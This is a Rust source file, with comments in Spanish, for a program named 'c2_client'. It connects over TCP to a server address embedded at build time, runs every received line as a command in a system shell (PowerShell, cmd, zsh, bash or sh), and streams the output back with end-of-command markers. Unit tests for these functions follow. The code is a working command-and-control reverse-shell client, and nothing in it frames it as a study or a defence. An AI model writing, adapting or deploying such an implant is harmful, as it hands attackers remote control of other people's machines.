use std::io;
use std::process::{ExitStatus, Stdio};
use std::time::Duration;
use tokio::io::{AsyncBufReadExt, AsyncRead, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpStream;
use tokio::process::{Child, Command};
use tokio::sync::{mpsc, watch};

mod generated {
    include!(concat!(env!("OUT_DIR"), "/c2_addr.rs"));
}

struct ShellSpec {
    program: &'static str,
    args: &'static [&'static str],
}

#[cfg(target_os = "windows")]
const SHELLS: &[ShellSpec] = &[
    ShellSpec {
        program: "pwsh.exe",
        args: &["-NoLogo", "-NoProfile", "-NonInteractive", "-Command", "-"],
    },
    ShellSpec {
        program: "powershell.exe",
        args: &["-NoLogo", "-NoProfile", "-NonInteractive", "-Command", "-"],
    },
    ShellSpec {
        program: "cmd.exe",
        args: &["/Q", "/D"],
    },
];

#[cfg(target_os = "macos")]
const SHELLS: &[ShellSpec] = &[
    ShellSpec {
        program: "/bin/zsh",
        args: &["-f"],
    },
    ShellSpec {
        program: "/bin/bash",
        args: &["--noprofile", "--norc"],
    },
    ShellSpec {
        program: "/bin/sh",
        args: &[],
    },
];

#[cfg(all(unix, not(target_os = "macos")))]
const SHELLS: &[ShellSpec] = &[ShellSpec {
    program: "sh",
    args: &[],
}];

const IO_BUFFER_SIZE: usize = 8192;
const WRITE_CHANNEL_CAPACITY: usize = 64;

// Un nieto puede heredar stdout/stderr y mantener los pipes abiertos después
// de que el shell termina. Damos un margen corto para drenar y cortamos.
// shortcut: un proceso en segundo plano sobrevive al comando; solo se mata
// el grupo completo cuando se cierra la sesión.
const DRAIN_TIMEOUT: Duration = Duration::from_millis(500);

// 1. Recibe una especificación y arma el Command (todavía sin lanzar).
fn build_shell_command(spec: &ShellSpec) -> Command {
    let mut cmd = Command::new(spec.program);

    cmd.args(spec.args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);

    // El shell y sus nietos comparten grupo: al desconectar se puede matar
    // todo junto sin tocar el grupo del propio cliente.
    #[cfg(unix)]
    cmd.process_group(0);

    cmd
}

#[cfg(unix)]
async fn terminate_child(child: &mut Child) {
    if let Some(pid) = child.id() {
        // SAFETY: pid es un hijo vivo y process_group(0) hizo que su grupo
        // tenga ese mismo id. SIGKILL al grupo limpia también a los nietos.
        unsafe {
            libc::kill(-(pid as i32), libc::SIGKILL);
        }
    }

    let _ = child.kill().await;
    let _ = child.wait().await;
}

#[cfg(not(unix))]
async fn terminate_child(child: &mut Child) {
    let _ = child.kill().await;
    let _ = child.wait().await;
}

// 2. Usa build_shell_command para spawnear el primer shell disponible.
fn spawn_shell() -> io::Result<Child> {
    let mut last_not_found = None;

    for spec in SHELLS {
        match build_shell_command(spec).spawn() {
            Ok(child) => return Ok(child),
            Err(e) if e.kind() == io::ErrorKind::NotFound => {
                last_not_found = Some(e);
            }
            Err(e) => return Err(e),
        }
    }

    Err(last_not_found.unwrap_or_else(|| {
        io::Error::new(io::ErrorKind::NotFound, "no hay ningún shell disponible")
    }))
}

// El servidor manda un comando por línea y no tiene framing: la única frontera
// observable es '\n'. Un envío multilínea se interpreta como varios comandos.
fn trim_command(line: &str) -> &str {
    line.trim_end_matches(['\r', '\n'])
}

fn exit_marker(status: ExitStatus) -> Vec<u8> {
    exit_marker_code(status.code().unwrap_or(-1))
}

fn exit_marker_code(code: i32) -> Vec<u8> {
    format!("\n__C2_CMD_END__:{code}\n").into_bytes()
}

// Lee un pipe del hijo y lo encola en el writer único del socket.
async fn forward_output<R>(mut reader: R, tx_out: mpsc::Sender<Vec<u8>>) -> io::Result<()>
where
    R: AsyncRead + Unpin,
{
    let mut buf = [0u8; IO_BUFFER_SIZE];

    loop {
        let n = reader.read(&mut buf).await?;
        if n == 0 {
            return Ok(());
        }

        tx_out
            .send(buf[..n].to_vec())
            .await
            .map_err(|_| io::Error::new(io::ErrorKind::BrokenPipe, "writer del socket cerrado"))?;
    }
}

// Un proceso hijo por comando: escribir el comando, drenar stdout/stderr y
// esperar con wait. Devuelve None si la sesión se cerró mientras ejecutaba.
async fn run_command(
    command: &str,
    tx_out: &mpsc::Sender<Vec<u8>>,
    shutdown: &mut watch::Receiver<bool>,
) -> io::Result<Option<ExitStatus>> {
    let mut child = spawn_shell()?;

    let mut child_in = child
        .stdin
        .take()
        .ok_or_else(|| io::Error::other("stdin del shell no disponible"))?;
    let child_out = child
        .stdout
        .take()
        .ok_or_else(|| io::Error::other("stdout del shell no disponible"))?;
    let child_err = child
        .stderr
        .take()
        .ok_or_else(|| io::Error::other("stderr del shell no disponible"))?;

    // Las lecturas arrancan antes de escribir el comando: si el shell falla
    // mientras lee un comando grande, sus pipes ya se están drenando.
    let mut out_task = tokio::spawn(forward_output(child_out, tx_out.clone()));
    let mut err_task = tokio::spawn(forward_output(child_err, tx_out.clone()));

    // El shell lee de stdin. Al cerrarlo, ejecuta el comando y termina.
    let write_result = async {
        child_in.write_all(command.as_bytes()).await?;
        child_in.write_all(b"\n").await?;
        child_in.flush().await
    }
    .await;
    drop(child_in);

    if let Err(e) = write_result {
        terminate_child(&mut child).await;
        out_task.abort();
        err_task.abort();
        let _ = out_task.await;
        let _ = err_task.await;
        return Err(e);
    }

    // Si el socket se corta, hay que matar y reapear el hijo; kill_on_drop es
    // solo una red de seguridad y no espera a que el proceso muera.
    let status = tokio::select! {
        status = child.wait() => status,
        _ = shutdown.changed() => {
            terminate_child(&mut child).await;
            out_task.abort();
            err_task.abort();
            let _ = out_task.await;
            let _ = err_task.await;
            return Ok(None);
        }
    };

    let status = match status {
        Ok(status) => status,
        Err(e) => {
            terminate_child(&mut child).await;
            out_task.abort();
            err_task.abort();
            let _ = out_task.await;
            let _ = err_task.await;
            return Err(e);
        }
    };

    // El wait ya volvió; drenamos lo que quede en los pipes y recién después
    // main envía la marca de fin.
    let drained = tokio::time::timeout(DRAIN_TIMEOUT, async {
        let _ = (&mut out_task).await;
        let _ = (&mut err_task).await;
    })
    .await;

    if drained.is_err() {
        out_task.abort();
        err_task.abort();
        let _ = out_task.await;
        let _ = err_task.await;
    }

    Ok(Some(status))
}

#[tokio::main]
async fn main() -> io::Result<()> {
    let addr = generated::DEFAULT_SERVER_ADDR;
    let stream = TcpStream::connect(addr).await?;
    println!("Conectado a {addr}");

    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    // Un único writer serializa stdout, stderr y las marcas de fin.
    let (tx_out, mut rx_out) = mpsc::channel::<Vec<u8>>(WRITE_CHANNEL_CAPACITY);
    let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

    let writer_shutdown = shutdown_tx.clone();
    let writer_task = tokio::spawn(async move {
        while let Some(chunk) = rx_out.recv().await {
            if write_half.write_all(&chunk).await.is_err() {
                writer_shutdown.send_replace(true);
                break;
            }
        }
    });

    // Leer comandos en una tarea aparte permite detectar el cierre del socket
    // mientras un comando sigue en ejecución y matar al hijo.
    let (tx_cmd, mut rx_cmd) = mpsc::channel::<String>(WRITE_CHANNEL_CAPACITY);
    let reader_shutdown = shutdown_tx.clone();
    let reader_task = tokio::spawn(async move {
        let mut line = String::new();

        loop {
            line.clear();

            match reader.read_line(&mut line).await {
                Ok(0) => {
                    reader_shutdown.send_replace(true);
                    break;
                }
                Ok(_) => {
                    let command = trim_command(&line);
                    if !command.is_empty() && tx_cmd.send(command.to_string()).await.is_err() {
                        break;
                    }
                }
                Err(e) => {
                    eprintln!("[c2_client] error leyendo comandos: {e}");
                    reader_shutdown.send_replace(true);
                    break;
                }
            }
        }
    });

    drop(shutdown_tx);

    // Cada comando se ejecuta y se espera por separado; la marca de fin sale
    // recién cuando run_command vuelve con el ExitStatus.
    while let Some(command) = rx_cmd.recv().await {
        match run_command(&command, &tx_out, &mut shutdown_rx).await {
            Ok(Some(status)) => {
                if tx_out.send(exit_marker(status)).await.is_err() {
                    break;
                }
            }
            Ok(None) => break,
            Err(e) => {
                let msg = format!("\n[c2_client] error ejecutando comando: {e}\n");
                if tx_out.send(msg.into_bytes()).await.is_err()
                    || tx_out.send(exit_marker_code(-1)).await.is_err()
                {
                    break;
                }
            }
        }
    }

    drop(tx_out);
    let _ = writer_task.await;
    reader_task.abort();
    let _ = reader_task.await;

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trim_command_quita_solo_fin_de_linea() {
        assert_eq!(trim_command("  echo hola  \r\n"), "  echo hola  ");
        assert_eq!(trim_command("echo hola"), "echo hola");
        assert_eq!(trim_command("\r\n"), "");
    }

    #[test]
    fn exit_marker_incluye_el_codigo() {
        assert_eq!(exit_marker_code(7), b"\n__C2_CMD_END__:7\n".to_vec());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn run_command_reenvia_salida_y_devuelve_el_estado() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let (_shutdown_tx, mut shutdown_rx) = watch::channel(false);

        let task = tokio::spawn(async move {
            run_command(
                "printf salida; printf error >&2; exit 3",
                &tx_out,
                &mut shutdown_rx,
            )
            .await
        });

        let mut output = Vec::new();
        while let Some(chunk) = rx_out.recv().await {
            output.extend_from_slice(&chunk);
        }

        let status = task.await.unwrap().unwrap().expect("comando cancelado");
        let output = String::from_utf8(output).unwrap();

        assert!(output.contains("salida"));
        assert!(output.contains("error"));
        assert_eq!(status.code(), Some(3));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn run_command_drena_salida_mas_grande_que_el_pipe() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let (_shutdown_tx, mut shutdown_rx) = watch::channel(false);

        let task = tokio::spawn(async move {
            run_command("yes x | head -c 262144", &tx_out, &mut shutdown_rx).await
        });

        let mut total = 0;
        while let Some(chunk) = rx_out.recv().await {
            total += chunk.len();
        }

        let status = task.await.unwrap().unwrap().expect("comando cancelado");
        assert!(status.success());
        assert_eq!(total, 262_144);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn run_command_se_cancela_si_se_cierra_la_sesion() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);
        shutdown_tx.send_replace(true);

        let task =
            tokio::spawn(async move { run_command("sleep 30", &tx_out, &mut shutdown_rx).await });

        let status = task.await.unwrap().unwrap();
        assert!(status.is_none());

        while rx_out.recv().await.is_some() {}
    }
}
